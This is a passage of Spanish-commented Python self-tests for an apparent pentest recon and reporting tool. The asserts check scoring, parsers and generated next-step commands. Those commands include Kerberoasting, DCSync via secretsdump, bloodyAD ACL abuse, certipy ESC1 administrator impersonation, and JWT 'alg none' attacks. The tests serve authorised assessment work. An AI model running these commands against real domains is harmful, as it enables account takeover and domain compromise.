            with _ctx.redirect_stdout(_io.StringIO()), _ctx.redirect_stderr(_io.StringIO()):
                write_reports(_nav_dir, "9.9.9.9", _nav_svc, {}, [], [], [], {}, [], None,
                              quiet=True, phases_done=[])
        finally:
            globals()["_all_findings"] = _real_af
        _nav_f = _nav_dir / "attack_navigator.json"
        assert _nav_f.exists(), "no se escribió attack_navigator.json"
        _nav = json.loads(_nav_f.read_text(encoding="utf-8"))
        assert _nav["domain"] == "enterprise-attack" and _nav["versions"]["layer"] == "4.5"
        assert _nav["name"] == "palantir 9.9.9.9"
        _nav_tech = {t["techniqueID"]: t for t in _nav["techniques"]}
        assert "T1557.001" in _nav_tech and _nav_tech["T1557.001"]["enabled"] is True
        assert "T1558.003" in _nav_tech and _nav_tech["T1558.003"]["score"] == 2   # dos Kerberoast
        # maxValue del gradiente = mayor score real (nunca 0==minValue → sin NaN en el heatmap)
        assert _nav["gradient"]["minValue"] == 0 and _nav["gradient"]["maxValue"] == 2
        # findings.json sigue llevando el 'mitre' en la forma propia de palantir (no se tocó)
        _nav_fj = json.loads((_nav_dir / "findings.json").read_text(encoding="utf-8"))
        assert any("id" in m and "sample" in m for m in _nav_fj.get("mitre", []))

    # La metodología PUBLICADA (apéndice HTML/MD) debe describir el algoritmo REAL de _posture_score
    # (ventana por severidad + presión log-amortiguada), no el viejo 'techo 70 / suelo crítico' retirado.
    _expo_line = next(_l for _l in _SEVERITY_METHOD_LINES if _l.startswith("Exposición"))
    assert "techo 70" not in _expo_line and "suelo crítico" not in _expo_line, _expo_line
    assert "1+lnn" in _expo_line.replace(" ", "") and "ventana" in _expo_line and "20-59" in _expo_line, _expo_line
    # Exposure score: vacío = 100 'buena'; ventana por peor severidad; presión log-amortiguada por volumen.
    assert _posture_score([])["score"] == 100 and _posture_score([])["band"] == "buena"
    _ps = _posture_score([("critica", "x"), ("media", "y")])
    assert _ps["score"] == 59 and _ps["band"] == "alta"          # suelo crítico activo
    assert _posture_score([("info", "a")])["score"] == 99
    _many = _posture_score([("critica", str(i)) for i in range(10)])
    # 10 críticas: presión 25·(1+ln10)=~83, raw ~17 → clampado al suelo de la ventana 'critica' (20).
    assert _many["weighted"] == 83 and _many["score"] == 20 and _many["band"] == "critica"
    # Regresión del bug "clavado en 30": un target AD real (muchas 'alta'/'media', 0 críticas) NO
    # debe saturar ni caer en banda 'critica'. Caso HTB Authority: 26 alta + 23 media + 34 info →
    # banda 'alta' (hay altas, no críticas), score discriminativo, nunca el viejo 30/100 fijo.
    _authority = _posture_score([("alta", str(i)) for i in range(26)]
                                + [("media", str(i)) for i in range(23)]
                                + [("info", str(i)) for i in range(34)])
    assert _authority["band"] == "alta" and 40 <= _authority["score"] <= 59, _authority
    # discrimina por volumen dentro de la banda: menos altas → score más alto (menos expuesto).
    _few = _posture_score([("alta", "a"), ("alta", "b"), ("alta", "c")])
    assert _few["band"] == "alta" and _few["score"] > _authority["score"], (_few, _authority)
    # banda = peor severidad presente: solo 'media' (aunque muchas) nunca llega a banda 'alta'.
    _med = _posture_score([("media", str(i)) for i in range(40)])
    assert _med["band"] == "media" and 60 <= _med["score"] <= 79, _med
    # _posture_breakdown: desglose AUDITABLE (conteos + presión) para el tooltip del informe. NO debe
    # imprimir 'peso×n' (sería engañoso: la presión está log-amortiguada, no es Σ peso·n) — solo
    # conteos ordenados por severidad + la presión real que devuelve _posture_score.
    _bd = _posture_breakdown(_posture_score([("critica", "x"), ("alta", "a"), ("alta", "b"), ("media", "m")]))
    assert "1 critica" in _bd and "2 alta" in _bd and "1 media" in _bd and "presión" in _bd
    assert "×" not in _bd and "x1" not in _bd and "x2" not in _bd   # sin la aritmética engañosa peso×n
    assert _bd.index("critica") < _bd.index("alta") < _bd.index("media")   # ordenado por severidad
    assert _posture_breakdown(_posture_score([])) == ""   # sin hallazgos → sin desglose
    assert _posture_breakdown({}) == "" and _posture_breakdown(None) == ""   # robusto ante dict vacío/None
    # coherencia: la presión del texto es EXACTAMENTE la que devuelve _posture_score (no se recalcula)
    _pbd = _posture_score([("alta", str(i)) for i in range(5)])
    assert f"presión {_pbd['weighted']}" in _posture_breakdown(_pbd)

    # _confidence_for: confianza ORTOGONAL a la severidad (confirmado/inferido/heurístico).
    # confirmado — evidencia de primera mano:
    assert _confidence_for("critica", "SMB: sesión nula permitida, listado de shares") == "confirmado"
    assert _confidence_for("alta", "WinRM: credenciales válidas (Pwn3d!) — administrador local") == "confirmado"
    assert _confidence_for("media", "FTP 21: login anónimo, acceso de lectura al root") == "confirmado"
    assert _confidence_for("alta", "DNS: AXFR permitido desde el DC") == "confirmado"      # transfer que funcionó
    # heurístico — candidato/sospecha por patrón, GANA sobre palabras de observación:
    assert _confidence_for("critica", "vsftpd 2.3.4: 3 exploits en exploit-db (peor: critica) — verificar") == "heuristico"
    assert _confidence_for("alta", "posible LFI en ?file= (el endpoint devuelve el contenido)") == "heuristico"  # 'posible' gana a 'devuelve'
    assert _confidence_for("media", "candidato a SSTI en el parámetro name") == "heuristico"
    assert _confidence_for("info", "Apache 2.4.49: probable CVE-2021-41773 por versión") == "heuristico"
    # inferido — deducción de hechos observados, sin marca de duda ni de observación directa:
    assert _confidence_for("alta", "Kerberos: cuenta con SPN ⇒ kerberoasteable") == "inferido"
    assert _confidence_for("media", "SMB 445: firma no obligatoria ⇒ relay NTLM viable") == "inferido"
    # el eje es independiente de la severidad: misma sev, distinta confianza; misma confianza, distinta sev
    assert _confidence_for("critica", "posible RCE") == "heuristico" and _confidence_for("info", "posible nota") == "heuristico"
    assert all(_confidence_for(s, t) in _CONF_DISP for s, t in
               [("critica", "x"), ("info", ""), ("baja", None)])     # siempre un nivel válido, incluso sin texto
    assert _confidence_for("info", None) == "inferido"               # None → default honesto

    # Cableado en el informe (drift-lock): exposición + apéndice ATT&CK + metodología llegan al
    # Markdown/HTML. Se parchea _all_findings con hallazgos fijos para no montar footprints reales.
    _real_all = globals()["_all_findings"]
    _svc_fx = [{"port": 445, "proto": "tcp", "name": "microsoft-ds", "product": "", "version": "",
                "extrainfo": "", "banner": "", "scripts": "", "state": "open"}]
    try:
        globals()["_all_findings"] = lambda *a, **k: [
            ("critica", "SMB 445: SMBGhost — CVE-2020-0796"),
            ("alta", "Kerberos: cuentas AS-REP roastables"),
        ]
        _md_fx = build_markdown("10.0.0.5", _svc_fx, {}, [], [], ["corp.local"], {}, [], None, "x")
        _html_fx = build_html("10.0.0.5", _svc_fx, {}, [], [], ["corp.local"], {}, [], None, "x")
    finally:
        globals()["_all_findings"] = _real_all
    assert "**Exposición:**" in _md_fx and "Apéndice · MITRE ATT&CK" in _md_fx and "T1558.004" in _md_fx
    assert "Metodología de severidad" in _md_fx
    assert "sec-mitre" in _html_fx and "sec-method" in _html_fx and "Postura · exposición" in _html_fx
    # confianza por hallazgo cableada en ambos informes (col. en la tabla MD + chip en HTML).
    # El fixture (SMBGhost/AS-REP) no trae marca de duda ni de observación → ambos 'inferido'.
    assert "| Sev | Conf. | Hallazgo |" in _md_fx and "| critica | inferido |" in _md_fx
    assert 'class="conf c-inferido"' in _html_fx and ">inferido<" in _html_fx

    # Filtro LDAP de Kerberoast: exige SPN y excluye equipos + gMSA/sMSA (no roasteables).
    assert "servicePrincipalName=*" in _KERBEROAST_LDAP_FILTER
    assert "objectCategory=computer" in _KERBEROAST_LDAP_FILTER
    assert "msDS-GroupManagedServiceAccount" in _KERBEROAST_LDAP_FILTER
    assert "msDS-ManagedServiceAccount" in _KERBEROAST_LDAP_FILTER
    assert _KERBEROAST_LDAP_FILTER.count("(") == _KERBEROAST_LDAP_FILTER.count(")")   # balanceado
    # H1: el next-step de Kerberoast manual lleva '<BASEDN>', que _fill_domain_placeholder parte en
    # componentes (DC=…,DC=…), NO el dominio con puntos. Antes salía 'DC=DOMINIO,DC=LOCAL' → el
    # reemplazo ciego de DOMINIO lo dejaba en 'DC=tombwatcher.htb,DC=LOCAL' → ldapsearch 'No such object'.
    _h1fp = [{"proto": "x", "next": ["ldapsearch -x -H ldap://1.2.3.4 -b '<BASEDN>' foo",
                                     "GetNPUsers DOMINIO/USER:PASS -request"]}]
    _fill_domain_placeholder(_h1fp, "tombwatcher.htb")
    assert "-b 'DC=tombwatcher,DC=htb'" in _h1fp[0]["next"][0], _h1fp[0]["next"][0]
    assert "DC=LOCAL" not in _h1fp[0]["next"][0] and "<BASEDN>" not in _h1fp[0]["next"][0]
    assert _h1fp[0]["next"][1] == "GetNPUsers tombwatcher.htb/USER:PASS -request"   # DOMINIO suelto sigue bien

    # ═══════════════════════════ 2.10.0 — selftests (otras herramientas del estilo) ═══════════════════════════

    # classify(): nuevos protocolos de nicho por nombre y por puerto.
    assert classify({"name": "cql", "port": 9042, "proto": "tcp"}) == "cassandra"
    assert classify({"name": "", "port": 9160, "proto": "tcp"}) == "cassandra"
    assert classify({"name": "distccd", "port": 3632, "proto": "tcp"}) == "distcc"
    assert classify({"name": "", "port": 3632, "proto": "tcp"}) == "distcc"
    assert classify({"name": "sip", "port": 5060, "proto": "udp"}) == "sip"
    assert classify({"name": "", "port": 5061, "proto": "tcp"}) == "sip"
    # No pisar protocolos ya existentes (9200 sigue elastic, no cassandra).
    assert classify({"name": "", "port": 9200, "proto": "tcp"}) == "elastic"

    # droopescan: Drupal entra en el recomendador CMS con su herramienta propia.
    assert _CMS_TOOL["drupal"] == "droopescan" and _CMS_TOOL["wordpress"] == "wpscan"
    assert _CMS_RE["drupal"].search("Powered by Drupal 9") and not _CMS_RE["drupal"].search("WordPress 6")

    # Apéndice AD CS ESC1-16: gated — vacío sin señal de AD CS, catálogo completo con ella.
    assert _adcs_esc_ref_lines([("info", "puerto 445 abierto")]) == []
    _esc = _adcs_esc_ref_lines([("critica", "AD CS: plantilla(s) vulnerable(s) ESC1")])
    assert len(_esc) == 16 and _esc[0][0] == "ESC1" and _esc[-1][0] == "ESC16"
    assert all(re.fullmatch(r"ESC\d{1,2}", _c) for _c, _d in _esc)   # códigos bien formados
    # Se renderiza en HTML/MD SOLO cuando hay AD CS (drift-lock), reusando el fixture de arriba.
    _real_all2 = globals()["_all_findings"]
    try:
        globals()["_all_findings"] = lambda *a, **k: [("critica", "AD CS: Web Enrollment (ESC8) habilitado")]
        _md_adcs = build_markdown("10.0.0.6", _svc_fx, {}, [], [], ["corp.local"], {}, [], None, "x")
        _html_adcs = build_html("10.0.0.6", _svc_fx, {}, [], [], ["corp.local"], {}, [], None, "x")
        globals()["_all_findings"] = lambda *a, **k: [("info", "solo un puerto 80, nada de AD")]
        _md_noadcs = build_markdown("10.0.0.7", _svc_fx, {}, [], [], ["corp.local"], {}, [], None, "x")
    finally:
        globals()["_all_findings"] = _real_all2
    assert "referencia ESC1-ESC16" in _md_adcs and "ESC16" in _md_adcs
    assert "sec-adcs" in _html_adcs and "ESC1-ESC16" in _html_adcs
    assert "ESC1-ESC16" not in _md_noadcs   # sin AD CS: el apéndice NO aparece

    # Apéndice abuso de ACL/DACL (P2): gated — vacío sin señal AD/LDAP, catálogo completo con ella.
    # Complementa la auditoría dinámica (_surface_acl_abuse): referencia estática de TODOS los edges.
    assert _acl_abuse_ref_lines([("info", "puerto 80 abierto, nada de directorio")]) == []
    _aclr = _acl_abuse_ref_lines([("critica", "AD (cred svc): GenericAll sobre 'Domain Admins'")])
    assert len(_aclr) == len(_ACL_ABUSE_REF)
    assert all(isinstance(_b, dict) and {"edge", "when", "steps"} <= set(_b) and _b["steps"] for _b in _aclr)
    _acl_edges = " · ".join(_b["edge"] for _b in _aclr)
    _acl_steps = " ".join(_s for _b in _aclr for _s in _b["steps"])
    for _tech in ("DCSync", "Shadow Cred", "Kerberoast", "AS-REP", "RBCD", "GPO",
                  "ReadGMSAPassword", "ReadLAPSPassword", "WriteOwner", "WriteDacl", "ForceChangePassword"):
        assert _tech in _acl_edges, _tech   # cada técnica tiene su propio bloque paso a paso
    for _tool in ("bloodyAD", "impacket-secretsdump", "impacket-GetUserSPNs", "impacket-GetNPUsers",
                  "impacket-getST", "certipy shadow", "hashcat -m 13100", "hashcat -m 18200", "pygpoabuse"):
        assert _tool in _acl_steps, _tool   # los comandos concretos de cada paso están presentes
    assert "LIMPIEZA" in _acl_steps   # el paso a paso incluye limpieza / rollback explícito
    # _copy_btn(ref=True): marca el botón data-ref para que copyall (pega el plan entero) lo SALTE —
    # las plantillas del apéndice ACL llevan placeholders y no deben mezclarse con los next-steps reales.
    assert 'data-ref="1"' in _copy_btn("bloodyAD ... set password ME", ref=True)
    assert 'data-ref' not in _copy_btn("nxc smb 10.0.0.1 -u u -p p")   # botón normal (next-step) sin marca
    _real_all3 = globals()["_all_findings"]
    try:
        globals()["_all_findings"] = lambda *a, **k: [("critica", "LDAP (cred u): DCSync permitido")]
        _md_acl = build_markdown("10.0.0.8", _svc_fx, {}, [], [], ["corp.local"], {}, [], None, "x")
        _html_acl = build_html("10.0.0.8", _svc_fx, {}, [], [], ["corp.local"], {}, [], None, "x")
        globals()["_all_findings"] = lambda *a, **k: [("info", "solo un puerto 80, sin directorio")]
        _md_noacl = build_markdown("10.0.0.9", _svc_fx, {}, [], [], ["corp.local"], {}, [], None, "x")
    finally:
        globals()["_all_findings"] = _real_all3
    assert "Abuso de ACL/DACL — paso a paso" in _md_acl and "ReadGMSAPassword" in _md_acl
    assert "### " in _md_acl and "impacket-getST" in _md_acl   # render por bloques (no tabla)
    assert "sec-aclref" in _html_acl and "bloodyAD" in _html_acl
    assert '<ol class="next">' in _html_acl and "paso a paso" in _html_acl   # pasos numerados por bloque
    assert "Abuso de ACL/DACL" not in _md_noacl   # sin AD/LDAP: el apéndice NO aparece

    # Nota de revisión manual + vulners NSE en la metodología (Reconnoitre: el recon es el principio).
    assert any("vulners" in _ln and "manual" in _ln.lower() for _ln in _SEVERITY_METHOD_LINES)

    # ═══════════════════════════ 2.10.0 — selftests (enum ampliada) ═══════════════════════════

    # W1 OpenAPI/Swagger body matcher
    assert _openapi_body_hit('{"openapi":"3.0.0","paths":{"/x":{}}}')
    assert _openapi_body_hit('<div id="swagger-ui">') and _openapi_body_hit('{"swagger":"2.0"}')
    assert not _openapi_body_hit("<html><body>página normal</body></html>")

    # W3 CORS
    assert _cors_finding("https://evil.com", {"access-control-allow-origin": "https://evil.com",
                         "access-control-allow-credentials": "true"})[0] == "alta"
    assert _cors_finding("https://evil.com", {"access-control-allow-origin": "https://evil.com"})[0] == "media"
    assert _cors_finding("https://evil.com", {"access-control-allow-origin": "null"})[0] == "media"
    assert _cors_finding("https://evil.com", {"access-control-allow-origin": "*"})[0] == "info"
    assert _cors_finding("https://evil.com", {}) is None
    assert _cors_finding("https://evil.com",
                         "HTTP/1.1 200\r\nAccess-Control-Allow-Origin: https://evil.com\r\n"
                         "Access-Control-Allow-Credentials: true\r\n")[0] == "alta"

    # W4 MurmurHash3 x86_32 (vectores mmh3 conocidos) + favicon hash determinista
    assert _murmur3_32(b"") == 0 and _murmur3_32(b"foo") == -156908512 and _murmur3_32(b"hello") == 613153351
    assert _murmur3_32(b"foo", 42) == -1322301282
    assert isinstance(_favicon_hash(b"abc"), int) and _favicon_hash(b"abc") == _favicon_hash(b"abc")

    # W6 GraphQL
    assert _graphql_body_hit('{"data":{"__typename":"Query"}}')
    assert _graphql_body_hit('{"errors":[{"message":"Must provide query string"}]}')
    assert not _graphql_body_hit("<html>página normal</html>")

    # W7 JWT (header decodificado → alg)
    import base64 as _b64t
    def _mkjwt(alg):
        _hd = _b64t.urlsafe_b64encode(json.dumps({"alg": alg, "typ": "JWT"}).encode()).rstrip(b"=").decode()
        _bd = _b64t.urlsafe_b64encode(b'{"sub":"1"}').rstrip(b"=").decode()
        return f"{_hd}.{_bd}.sig"
    _jnone = _jwt_findings("Authorization: Bearer " + _mkjwt("none"))
    assert _jnone[0][0] == "alta"
    # (sev, texto, cmd): el cmd lleva el TOKEN REAL y jwt_tool -X a — paso concreto, no genérico
    assert len(_jnone[0]) == 3 and _mkjwt("none") in _jnone[0][2] and "jwt_tool" in _jnone[0][2] and "-X a" in _jnone[0][2]
    assert _jwt_findings(_mkjwt("HS256"))[0][0] == "media" and "-C -d" in _jwt_findings(_mkjwt("HS256"))[0][2]
    assert _jwt_findings(_mkjwt("RS256"))[0][0] == "info" and "-X k" in _jwt_findings(_mkjwt("RS256"))[0][2]
    assert _jwt_findings("aquí no hay ningún token, solo texto plano") == []
    # Bug real: deduplicaba por el HEADER decodificado (casi siempre idéntico entre tokens del
    # mismo backend, mismo alg), no por el token completo — un segundo token distinto (p. ej. de
    # admin) con el MISMO alg que el primero visto se perdía en silencio. Dos tokens HS256 con
    # payload distinto (header idéntico) deben reportarse los DOS, no solo el primero.
    def _mkjwt2(alg, sub):
        _hd2 = _b64t.urlsafe_b64encode(json.dumps({"alg": alg, "typ": "JWT"}).encode()).rstrip(b"=").decode()
        _bd2 = _b64t.urlsafe_b64encode(json.dumps({"sub": sub}).encode()).rstrip(b"=").decode()
        return f"{_hd2}.{_bd2}.sig{sub}"
    _tok_user, _tok_admin = _mkjwt2("HS256", "user1"), _mkjwt2("HS256", "admin")
    _jboth = _jwt_findings(f"{_tok_user} ... más adelante ... {_tok_admin}")
    assert len(_jboth) == 2, f"deduplicó por header en vez de por token completo: {_jboth}"
    assert _tok_user in _jboth[0][2] and _tok_admin in _jboth[1][2]
    # Bug real relacionado: el preview (antes solo los 20 primeros chars = el header, idéntico
    # entre tokens del mismo alg) hacía que el TEXTO del hallazgo fuera idéntico para dos tokens
    # distintos → _attach_cmd (que vincula por texto) sobreescribía el comando del primero con el
    # del segundo. Los dos textos deben ser DISTINTOS para que ninguno se pise.
    assert _jboth[0][1] != _jboth[1][1], f"preview colisiona, _attach_cmd perdería un comando: {_jboth}"
    _res_jwt = _fp("web", "Web", [80])
    for _jsev, _jtxt, _jcmd in _jboth:
        _jft = f"Web 80: {_jtxt}"
        _res_jwt["findings"].append((_jsev, _jft))
        _attach_cmd(_res_jwt, _jft, [_jcmd])
    assert len(_res_jwt["_cmd_for"]) == 2, f"colisión real en _cmd_for: {_res_jwt['_cmd_for']}"
    assert any(_tok_user in v[0] for v in _res_jwt["_cmd_for"].values())
    assert any(_tok_admin in v[0] for v in _res_jwt["_cmd_for"].values())

    # W8 SSTI/SSRF candidates
    _sst = _ssti_candidates(["http://x/p?name=bob&id=1"], [{"action": "/c", "parameters": ["template", "z"]}])
    assert any(h["name"] == "name" for h in _sst) and any(h["name"] == "template" for h in _sst)
    assert not any(h["name"] == "id" for h in _sst)
    _sst_tips = _ssti_tips(_sst)
    assert _sst_tips and _ssti_tips([]) == []
    # tplmap está muerto (py2) → se recomienda ejecutar SSTImap (fork py3), nunca 'tplmap -u'.
    assert any("sstimap -u" in t.lower() for t in _sst_tips), _sst_tips
    assert not any("tplmap -u" in t.lower() for t in _sst_tips), _sst_tips
    _ssr = _ssrf_candidates(["http://x/p?url=http://a&q=1"], [])
    assert any(h["name"] == "url" for h in _ssr) and _ssrf_tips(_ssr) and _ssrf_tips([]) == []

    # W10 DMARC spoofability
    assert _dmarc_verdict("")[0] == "media" and _dmarc_verdict("v=DMARC1; p=none")[0] == "media"
    assert _dmarc_verdict("v=DMARC1; p=quarantine")[0] == "info"
    assert _dmarc_verdict("v=DMARC1; p=reject; rua=mailto:x") is None

    # L1 SSH algo audit (Terrapin + débiles)
    _algos_vuln = "encryption_algorithms: chacha20-poly1305@openssh.com, aes128-ctr\nmac: hmac-sha2-256"
    assert any("Terrapin" in t for _s, t in _ssh_algo_findings(_algos_vuln))
    _algos_safe = _algos_vuln + "\nkex_algorithms: curve25519-sha256, kex-strict-s-v00@openssh.com"
    assert not any("Terrapin" in t for _s, t in _ssh_algo_findings(_algos_safe))   # strict-kex mitiga
    _cf_algos = _ssh_algo_findings("enc: aes128-cbc,3des-cbc\nmac: hmac-md5\nhostkey: ssh-rsa\nkex: diffie-hellman-group1-sha1")
    assert any("CBC" in t for _s, t in _cf_algos) and any("host key" in t for _s, t in _cf_algos)
    assert any("KEX" in t for _s, t in _cf_algos) and _ssh_algo_findings("") == []
    # L1 regresión: un OpenSSH moderno ofrece el MAC plano Y su variante -etm a la vez; el token plano
    # (hmac-sha1, umac-64) SIGUE siendo débil y debe marcarse pese a que exista "-etm@openssh.com".
    _macs_modern = _ssh_algo_findings("mac_algorithms: hmac-sha1,hmac-sha1-etm@openssh.com,umac-64@openssh.com,umac-64-etm@openssh.com")
    assert any("MACs" in t and "hmac-sha1" in t and "umac-64" in t for _s, t in _macs_modern), _macs_modern
    # …y si SOLO está la variante -etm (sin el token plano), no se marca ese MAC
    assert not any("MACs" in t for _s, t in _ssh_algo_findings("mac_algorithms: hmac-sha1-etm@openssh.com,hmac-sha2-256"))

    # L2 NIS/ypserv
    assert _nis_from_rpcinfo("    100004    2,1   udp  ypserv")[0] == "media"
    assert _nis_from_rpcinfo("    100003    3     tcp  nfs") is None
    assert len(_nis_recon_cmds("10.0.0.1")) >= 3

    # G1 parseo de 'certipy find'
    _cf_out = ("Certificate Templates\n  0\n    Template Name                       : VulnTemplate\n"
               "    [!] Vulnerabilities\n      ESC1                              : enrollee supplies subject\n"
               "Certificate Authorities\n  0\n    CA Name                             : CORP-DC01-CA\n")
    _pcf = _parse_certipy_find(_cf_out)
    assert _pcf["templates"] == ["VulnTemplate"] and _pcf["cas"] == ["CORP-DC01-CA"] and "ESC1" in _pcf["escs"]
    assert _parse_certipy_find("") == {"templates": [], "cas": [], "escs": [], "esc_templates": {}, "ca_dns": []}
    # Los ESC salen SOLO de '[!] Vulnerabilities', nunca de '[*] Remarks': certipy escribe ahí notas
    # que NO son hallazgos ('ESC2/ESC3 Target Template: ... not a vulnerability by itself', 'ESC8:
    # Channel Binding couldn't be verified') en cualquier plantilla/CA listada (formato verificado
    # contra commands/find.py de certipy 4.8.2 y 5.1.0). Antes una plantilla ESC1 con esquema v1 se
    # reportaba además como ESC2+ESC3 y la CA salía como ESC8 CRÍTICA sin serlo.
    _cf_rem = ("Certificate Authorities\n  0\n"
               "    CA Name                             : corp-CA\n"
               "    DNS Name                            : ca01.corp.local\n"
               "    [*] Remarks\n"
               "      ESC8                              : Channel Binding couldn't be verified for HTTPS Web Enrollment.\n"
               "Certificate Templates\n  0\n"
               "    Template Name                       : TplA\n"
               "    [!] Vulnerabilities\n"
               "      ESC1                              : Enrollee supplies subject and template allows client authentication.\n"
               "    [*] Remarks\n"
               "      ESC2 Target Template              : Template can be targeted as part of ESC2 exploitation. This is not a vulnerability by itself.\n"
               "      ESC3 Target Template              : Template can be targeted as part of ESC3 exploitation.\n"
               "  1\n"
               "    Template Name                       : TplB\n"
               "    [!] Vulnerabilities\n"
               "      ESC4                              : User has dangerous permissions.\n"
               "      ESC11                             : (sintético: comprueba el orden numérico)\n")
    _pcf_rem = _parse_certipy_find(_cf_rem)
    assert _pcf_rem["escs"] == ["ESC1", "ESC4", "ESC11"], _pcf_rem["escs"]   # ni ESC2/ESC3/ESC8; orden numérico
    assert _pcf_rem["esc_templates"] == {"ESC1": ["TplA"], "ESC4": ["TplB"], "ESC11": ["TplB"]}, _pcf_rem
    assert _pcf_rem["ca_dns"] == ["ca01.corp.local"] and _pcf_rem["cas"] == ["corp-CA"], _pcf_rem
    # 'Certificate Authorities' se imprime SIEMPRE, también sin AD CS: no vale como "hay CA".
    assert not _certipy_has_ca("Certificate Authorities                 : [!] Could not find any CAs\n"
                               "Certificate Templates                   : [!] Could not find any certificate templates\n")
    assert _certipy_has_ca(_cf_rem) and not _certipy_has_ca("")
    # Cómo terminó el find: solo 'ok' permite afirmar algo sobre AD CS.
    assert _certipy_find_status(0, "[-] Got error: socket ssl wrapping error: [Errno 104] Connection reset by peer") == "error"
    assert _certipy_find_status(None, "[*] Finding certificate templates") == "timeout"
    assert _certipy_find_status(1, "Traceback (most recent call last):\nImportError: x") == "crash"
    assert _certipy_find_status(0, _cf_rem) == "ok" and _certipy_find_status(1, _cf_rem) == "ok"
    assert _certipy_err_text("[!] KRB5CCNAME environment variable not set\n[-] Got error: socket ssl wrapping error\n"
                             "[-] Use -debug to print a stacktrace") == "socket ssl wrapping error"
    assert _certipy_err_text("todo bien") == ""
    # El flag de esquema LDAP cambió de nombre entre versiones (ayudas reales de 5.1.0 y 4.8.2).
    assert _certipy_scheme_flag_from_help("  [-ldap-scheme ldap scheme] [-ldap-port port]\n  -ldap-scheme ldap scheme\n"
                                          "        LDAP connection scheme to use (default: ldaps)") == "-ldap-scheme"
    assert _certipy_scheme_flag_from_help("  [-scheme ldap scheme] [-dc-ip ip address]\n  -scheme ldap scheme") == "-scheme"
    assert _certipy_scheme_flag_from_help("usage: otra cosa") is None and _certipy_scheme_flag_from_help("") is None
    # _certipy_add_conn: los comandos sugeridos heredan lo que el DC necesita, sin duplicar ni tocar
    # 'auth'/'relay'/comentarios; 'req'/'ca' apuntan al host de la CA, el resto al DC.
    _cac = _certipy_add_conn("certipy req -u a@corp.local -p X -ca CA -template T -dc-ip 10.0.0.1   # nota 'certipy req ... -x'",
                             krb=True, dc_host="dc01.corp.local", ca_host="ca01.corp.local", scheme=("-ldap-scheme", "ldap"))
    assert _cac.startswith("certipy req -k -target ca01.corp.local -ldap-scheme ldap -u a@corp.local"), _cac
    assert _cac.endswith("   # nota 'certipy req ... -x'"), _cac   # el comentario no se toca
    assert _certipy_add_conn(_cac, krb=True, dc_host="dc01.corp.local", ca_host="ca01.corp.local",
                             scheme=("-ldap-scheme", "ldap")) == _cac   # idempotente
    assert _certipy_add_conn("certipy shadow auto -u a@corp.local -p X -account V -dc-ip 10.0.0.1", krb=True,
                             dc_host="dc01.corp.local", ca_host="ca01.corp.local") == \
        "certipy shadow -k -target dc01.corp.local auto -u a@corp.local -p X -account V -dc-ip 10.0.0.1"
    assert _certipy_add_conn("KRB5CCNAME=V.ccache certipy-ad req -k -dc-ip 10.0.0.1 -ca CA -template T", krb=True,
                             dc_host="dc01.corp.local") == \
        "KRB5CCNAME=V.ccache certipy-ad req -target dc01.corp.local -k -dc-ip 10.0.0.1 -ca CA -template T"
    for _same in ("certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1", "certipy relay -target 'rpc://10.0.0.1' -ca CA",
                  "# si 'certipy req' falla con X: es de RED", "nxc ldap 10.0.0.1 -u a -p b -M adcs"):
        assert _certipy_add_conn(_same, krb=True, dc_host="dc01.corp.local", scheme=("-ldap-scheme", "ldap")) == _same, _same
    assert _certipy_add_conn("certipy find -u a@corp.local -p X -dc-ip 10.0.0.1") == "certipy find -u a@corp.local -p X -dc-ip 10.0.0.1"

    # 2.19.2 _certipy_req_auth_cmds: ESC1/ESC6 suplantan a administrator (-upn → .pfx administrator),
    # el resto (ESC2/ESC9/…) pide el cert tal cual (.pfx del propio usuario). 'ca'/'tpl' llegan ya quoted.
    _rq1, _au1, _pk1 = _certipy_req_auth_cmds("john", "corp.local", "-p PASS", "'CORP-CA'", "'WebSrv'", ["ESC1"], "10.0.0.1")
    assert "-upn administrator@corp.local" in _rq1 and "-template 'WebSrv'" in _rq1 and "-ca 'CORP-CA'" in _rq1
    assert "DOMAIN_SID-500" in _rq1   # aviso -sid para DCs parcheados (StrongCertificateBindingEnforcement)
    assert _au1.startswith("certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1")
    # N8 PKINITtools fallback (dirkjanm): la identidad PKINIT coincide con el .pfx (administrator para ESC1/6).
    assert _pk1.startswith("gettgtpkinit.py -cert-pfx administrator.pfx corp.local/administrator administrator.ccache")
    assert "getnthash.py -key <ASREP-key> corp.local/administrator" in _pk1 and "KRB5CCNAME=administrator.ccache" in _pk1
    assert "KRB_AP_ERR_SKEW" in _pk1 and "ntpdate 10.0.0.1" in _pk1   # el motivo #1 de fallo + la sincronización
    _rq6, _au6, _pk6 = _certipy_req_auth_cmds("john", "corp.local", "-p PASS", "'CA'", "'T'", ["ESC6"], "10.0.0.1")
    assert "-upn administrator@corp.local" in _rq6 and _au6.startswith("certipy auth -pfx administrator.pfx")
    assert "(ESC6)" in _rq6   # ESC6 (SAN arbitrario a nivel CA) también suplanta, por sí solo
    assert "administrator.pfx" in _pk6
    _rq2, _au2, _pk2 = _certipy_req_auth_cmds("john", "corp.local", "-p PASS", "'CA'", "'T'", ["ESC2"], "10.0.0.1")
    assert "-upn" not in _rq2 and _au2.startswith("certipy auth -pfx john.pfx")   # ESC2: sin suplantación por SAN
    assert "DOMAIN_SID-500" not in _rq2
    assert _pk2.startswith("gettgtpkinit.py -cert-pfx john.pfx corp.local/john john.ccache")   # .pfx del propio usuario

    # G3 enum AD CS por LDAP sin certipy — con la credencial REAL rellenada (H5: nada de '-p PASS'
    # literal que no autentica; el secreto va en la línea nxc y en LDAPPassword de msf).
    _alc = _adcs_ldap_recon_cmds("10.0.0.1", "wwhite", "inlanefreight.local", "-p Mach1ne!")
    assert len(_alc) == 3 and any("pKICertificateTemplate" in c for c in _alc)
    assert any("DC=inlanefreight,DC=local" in c for c in _alc) and any("-M adcs" in c for c in _alc)
    assert any("-u wwhite -p Mach1ne! -M adcs" in c for c in _alc), _alc          # nxc: credencial real, no 'PASS'
    assert any("set LDAPPassword Mach1ne!" in c for c in _alc), _alc              # msf: contraseña real
    assert not any("-p PASS" in c for c in _alc), _alc                            # ningún placeholder sin rellenar
    # Con hash ('-H …') la línea msf no puede usar contraseña → deja el placeholder PASS, pero nxc sí lo usa
    _alc_h = _adcs_ldap_recon_cmds("10.0.0.1", "wwhite", "corp.local", "-H aad3b435b51404eeaad3b435b51404ee")
    assert any("-H aad3b435b51404eeaad3b435b51404ee -M adcs" in c for c in _alc_h), _alc_h
    assert any("set LDAPPassword PASS" in c for c in _alc_h), _alc_h

    # ── v2.32.0: cobertura de funciones sin test directo ──────────────────────────────────────
